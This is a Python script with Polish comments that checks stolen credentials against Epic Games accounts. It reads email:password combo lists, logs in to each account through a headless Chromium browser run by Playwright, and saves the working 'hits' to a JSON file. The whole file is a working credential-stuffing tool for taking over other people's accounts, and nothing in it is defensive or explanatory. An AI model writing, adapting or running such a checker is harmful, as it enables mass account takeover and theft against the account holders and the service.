import asyncio
from playwright.async_api import async_playwright
import os
import json

# Konfiguracja
COMBO_FILE = "combos.txt"
RESULTS_FILE = "results.json"
TIMEOUT = 30000  # Czas oczekiwania w ms

async def check_account(email, password):
    """
    Spróbuj zalogować się na konto Epic Games.
    Zwraca True jeśli zalogowano sukcesem, False inaczej.
    """
    async with async_playwright() as p:
        # Uruchom przeglądarkę z flagami dla VPS (żeby nie crashowała)
        browser = await p.chromium.launch(
            headless=True,
            args=[
                '--no-sandbox',
                '--disable-setuid-sandbox',
                '--disable-dev-shm-usage',
                '--disable-gpu'
            ]
        )
        
        context = await browser.new_context()
        page = await context.new_page()
        
        try:
            # 1. Wejdź na stronę logowania
            print(f"[+] Próba logowania: {email}")
            await page.goto("https://www.epicgames.com/idn/login/", wait_until="networkidle")
            
            # Czekaj aż strona się całkowicie załaduje
            await page.wait_for_load_state("networkidle")
            
            # 2. Wpisz Email
            # Szukamy inputa tekstowego (email)
            # Czasami pole ma id="username", ale bezpieczniej szukać po typie
            await page.wait_for_selector('input[type="text"], input[name="username"]', timeout=10000)
            await page.fill('input[type="text"], input[name="username"]', email)
            
            # Kliknij "Next" lub "Continue"
            # Przycisk "Next" ma często klasę .btn-primary lub text "Next"
            # Spróbujmy kliknąć przycisk submit ogólnie, albo konkretny przycisk Next
            next_button = await page.query_selector('button[type="submit"], button:has-text("Next"), button:has-text("Continue")')
            if next_button:
                await next_button.click()
                # Czekaj aż pojawi się pole hasła
                await page.wait_for_selector('input[type="password"]', timeout=10000)
            else:
                # Jeśli nie ma przycisku Next (np. od razu proszą o hasło), czekamy na hasło
                await page.wait_for_selector('input[type="password"]', timeout=10000)

            # 3. Wpisz Hasło
            await page.fill('input[type="password"]', password)
            
            # 4. Kliknij "Log In"
            # Przycisk logowania ma często data-testid="login-button"
            login_button = await page.query_selector('button[data-testid="login-button"], button:has-text("Log In")')
            if login_button:
                await login_button.click()
            else:
                # Fallback: kliknij pierwszy przycisk submit
                await page.click('button[type="submit"]')

            # 5. Czekaj na przeładowanie strony po zalogowaniu
            await asyncio.sleep(5)
            
            # 6. Sprawdź czy jesteśmy zalogowani
            current_url = page.url
            
            # Jeśli URL nadal zawiera "login", to znaczy że logowanie nie powiodło się
            if "login" in current_url.lower():
                return False
            
            # Jeśli jesteśmy na stronie profilu lub dashboardu, to sukces
            return True

        except Exception as e:
            print(f"[-] Błąd przy {email}: {e}")
            return False
        finally:
            await browser.close()

async def main():
    # Sprawdź czy plik z combo istnieje
    if not os.path.exists(COMBO_FILE):
        print(f"[!] Plik {COMBO_FILE} nie istnieje!")
        return

    # Wczytaj combo
    with open(COMBO_FILE, 'r', encoding='utf-8') as f:
        lines = f.read().strip().split('\n')
    
    # Filtruj puste linie
    combos = [line.strip() for line in lines if line.strip()]
    
    print(f"[+] Znaleziono {len(combos)} kont do sprawdzenia")
    
    hits = []
    no_hits = []
    
    for i, combo in enumerate(combos):
        if '@' in combo and ':' in combo:
            email, password = combo.split(':', 1)
            result = await check_account(email, password)
            
            if result:
                hits.append(combo)
                print(f"[+] HIT: {combo}")
            else:
                no_hits.append(combo)
                print(f"[-] NO HIT: {combo}")
        else:
            print(f"[!] Nieprawidłowy format: {combo}")
            
        # Opcjonalnie: pauza między sprawdzaniami żeby nie obciążyć serwera
        await asyncio.sleep(1)

    # Zapisz wyniki
    results = {
        "hits": hits,
        "no_hits": no_hits
    }
    
    with open(RESULTS_FILE, 'w', encoding='utf-8') as f:
        json.dump(results, f, indent=4, ensure_ascii=False)
        
    print("\n[*] Podsumowanie:")
    print(f"    Hits: {len(hits)}")
    print(f"    No Hits: {len(no_hits)}")
    print(f"[+] Wyniki zapisane w {RESULTS_FILE}")

if __name__ == "__main__":
    asyncio.run(main())
